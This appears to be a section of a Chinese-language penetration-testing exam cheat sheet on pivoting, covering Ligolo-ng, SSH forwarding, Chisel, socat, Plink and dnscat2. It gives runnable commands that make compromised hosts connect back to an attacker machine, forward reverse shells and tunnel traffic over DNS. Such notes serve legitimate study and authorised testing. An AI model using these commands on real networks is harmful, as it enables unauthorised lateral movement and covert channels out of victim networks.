# 7. Pivot、隧道與轉發

<a id="sec-7"></a>

## 7.0 主線：Ligolo-ng

預設先用 Ligolo-ng 建立 TUN route。它涵蓋多數「需要存取多台內網主機或多個 TCP 服務」的情境；SSH `-L` 與 Chisel 只在 Ligolo 不適合或只需要單一轉發時作為備案。

| 情境 | 做法 | 驗證方式 |
| :--- | :--- | :--- |
| 多個內網主機 / TCP 服務 | Ligolo-ng agent + `autoroute` | `ip route` → TCP connect → service |
| 第二層內網 | 第二層 Ligolo agent + 第一層 listener | 新 agent session → `autoroute` → 內網服務 |
| 只有一個內網或 localhost 服務 | SSH `-L`（備案） | `curl` / `nc` 該 local port |
| Pivot 只能 outbound HTTP/HTTPS | Chisel reverse（備案） | client session → reverse port |
| 只能使用 SOCKS | Chisel `R:socks` 或 SSH `-D`（備案） | `proxychains` + `nmap -sT` |

Ligolo 建立的是攻擊機到 pivot 後方網段的 TUN route，成功後一般 TCP 工具可直接使用內網 IP，不必為每個 port 設定 `proxychains`。若退回 SOCKS，不能使用 SYN scan、UDP 或依賴 ICMP 的 discovery；先驗證單一 TCP port，再擴大到 service enumeration。

```text
取得 pivot shell → Kali 啟動 ligolo-proxy
  → pivot 啟動 agent → proxy console 選 session
  → ifconfig/autoroute → Kali 驗證 route/TCP/service
```

---

## 7.1 Ligolo-ng 操作卡

### 第一層：agent、route、service

```bash
# Kali / proxy
sudo ligolo-proxy -selfcert
ligolo-ng >> ifcreate --name pivot

# M1 / pivot host
ligolo-agent -connect <ATTACK_HOST>:11601 -ignore-cert -retry
```

回到 proxy console：

```bash
ligolo-ng >> session
[Agent : M1] » tunnel_start --tun pivot
[Agent : M1] » route_add --name pivot --route <INTERNAL_NETWORK>/<CIDR>
# OR
[Agent : M1] » autoroute
```

選定 M1 看得到的內網後，再從 Kali 驗證：

```bash
ip route
ping -c 1 <INTERNAL_IP>
nmap --unprivileged -n -sV -p 445,3389,5985 <INTERNAL_IP>
```

驗證順序固定為 `session → route → TCP port → service/banner → credential → permission`。

### Magic CIDR：連到 pivot 自己的 localhost

Ligolo-ng 的 magic CIDR `240.0.0.0/4` 用來把 agent/pivot 的 `127.0.0.1` 服務映射到 TUN。它不是真實內網，不能取代目標網段的 `autoroute`。

```text
[Agent : M1] 的 127.0.0.1:<PORT>
              ↑
Kali → 240.0.0.1:<PORT> → pivot → M1 localhost
```

在 proxy console 手動加入 `/32` route 後，用 `240.0.0.1` 測試 pivot 本機服務：

```text
route_add --name pivot --route 240.0.0.1/32
```

```bash
# 以 TCP connect/unprivileged 方式確認 pivot localhost 的服務
nmap --unprivileged -n -sV 240.0.0.1
curl http://240.0.0.1:<PORT>/
```

如果 `route_add` 顯示 `file exists`，先用 `iflist` 檢查既有 route/interface。清理時使用對應的 `route_del`，不要把 `240.0.0.1/32` 當成真實目標網段。

### Double pivot：M2 需要第二個 agent

```text
Kali / proxy ← M1 agent ──> M1 listener ──> M2 agent ──> A1
```

在 M1 的 agent session 建立 listener，讓 M2 連到 M1：

```text
[Agent : M1] » listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:11601 --tcp
listener_list
```

接著在 M2 執行：

```bash
ligolo-agent -connect <M1_INTERNAL_IP>:4444 -ignore-cert -retry
```

proxy 出現 M2 session 後，重新執行 `session`、`ifconfig`、`autoroute`，再驗證 A1 的 route 與服務。

### 只轉發一個 callback/service port：不需要 M2 agent

如果目標只是把 M1 後方的一個 port 轉到 Kali listener，例如 A1 的 reverse shell 或單一 Web/DB port，只建立一條 listener forwarding：

```text
[Agent : M1] » listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
```

這條路徑只轉發指定 TCP port，Kali 不會因此取得 A1 的完整網段存取，也不會產生第二個 agent session。需要掃描多個服務或進入更深網段時，使用上一節的 M2 agent + `autoroute`。

## 7.2 備案：SSH `-L` 與 Chisel

### SSH `-L`：單一服務或 localhost service

只需要一個 DB、Web 或 pivot 自己的 localhost port 時，用 local port forwarding 即可；指令在攻擊機執行。

```bash
# Kali:8080 → Pivot → Internal:3306
ssh -N -L 8080:<INTERNAL_IP>:3306 <USER>@<PIVOT>

# 驗證 local port
nc -nv 127.0.0.1 8080
```

若要經由既有 SOCKS 連線下一跳 SSH，才使用 ProxyCommand：

```bash
ssh -o ProxyCommand="ncat --proxy 127.0.0.1:1080 --proxy-type socks5 %h %p" \
  <USER>@<DEEP_TARGET>
```

其他 SSH 方向：

```bash
# Pivot 上執行：Kali:8080 → Pivot → Internal:80
ssh -N -R 8080:<INTERNAL_IP>:80 <KALI_USER>@<KALI_IP>

# Kali 上執行：建立本機 SOCKS5 1080，出口在 Pivot
ssh -N -D 1080 <USER>@<PIVOT>

# 只有 reverse SSH 可用且 server 支援 remote dynamic forwarding 時
ssh -N -R 1080 <KALI_USER>@<KALI_IP>
```

SOCKS 寫入 `/etc/proxychains4.conf` 後，用 TCP connect 測試：

```text
socks5 127.0.0.1 1080
```

```bash
proxychains nmap -sT -Pn -n -p 22,80,445,3389,5985 <INTERNAL_IP>
```

`-L` 是 Kali 開 port、流量從 SSH server 出口；`-R` 是 SSH server 端開 port、流量從
client 出口；`-D` 是 SOCKS。`-R 1080` 的 dynamic 模式需要 OpenSSH 7.6+。畫錯方向時，
不要一直換 port，先把 listener 位置畫出來。

### Chisel：只能 outbound 或無法建立 TUN 時

Chisel 以 HTTP transport 建立 TCP tunnel；只有在 target/pivot 不能直接連回 Ligolo proxy、或環境只允許 HTTP/HTTPS 出站時才切換。攻擊機啟動 server，pivot 啟動 client：

```bash
# Kali / server
./chisel server -p 8000 --reverse

# Pivot / client：把 pivot 後方服務反向映射到 Kali:8080
./chisel client <KALI_IP>:8000 R:8080:<INTERNAL_IP>:80

# 或建立 reverse SOCKS（備案，不取代 Ligolo route）
./chisel client <KALI_IP>:8000 R:socks
proxychains nmap -sT -Pn -p 22,80,445 <INTERNAL_IP>
```

Chisel 的 reverse remote 方向是「server 端開 port、client 端連到目標」；建立 tunnel 後仍要分開驗證 listener、TCP port、service 與 credentials。

## 7.3 單一 port 的其他備案

```text
# socat：Pivot:4444 → Internal:443
socat TCP-LISTEN:4444,fork,reuseaddr TCP:<INTERNAL_IP>:443

# sshuttle：有 SSH credential、pivot 有 Python 3
sudo sshuttle -r <USER>@<PIVOT> <INTERNAL_NET>/<CIDR>

# Plink：Windows 沒有 OpenSSH 時，Kali:9833 → Windows pivot:3389
plink.exe -ssh -l <KALI_USER> -pw '<PASS>' `
  -R 127.0.0.1:9833:127.0.0.1:3389 <KALI_IP>
```

需要多主機、多服務或多層 pivot 時仍回 Ligolo。Plink 的密碼會出現在 process command line，
只適合考場臨時使用。

## 7.4 DNS tunneling：只有 DNS 是唯一出口時

DNS tunnel 頻寬低、排錯麻煩，不是一般 pivot 的替代品。只有確認 TCP/HTTP/SSH/Ligolo
都走不通，但目標能對你控制的 domain 做 DNS query 時才考慮 `dnscat2`。

```bash
# Kali / authoritative DNS side
sudo dnscat2-server <DOMAIN> --secret=<SECRET>

# Linux client
./dnscat <DOMAIN> --secret=<SECRET>
```

```powershell
Import-Module .\dnscat2.ps1
Start-Dnscat2 -Domain <DOMAIN> -Secret <SECRET>
```

Server 看到 session 後進入對應 window，再建立單一 port forward：

```text
window -i <SESSION_ID>
listen 127.0.0.1:8080 <INTERNAL_IP>:80
```

這條路徑需要正確的 authoritative DNS／domain delegation；只看到 UDP 53 開放不代表可用。
先確認 query 確實到得了 server，再處理 client session 與 port forward。
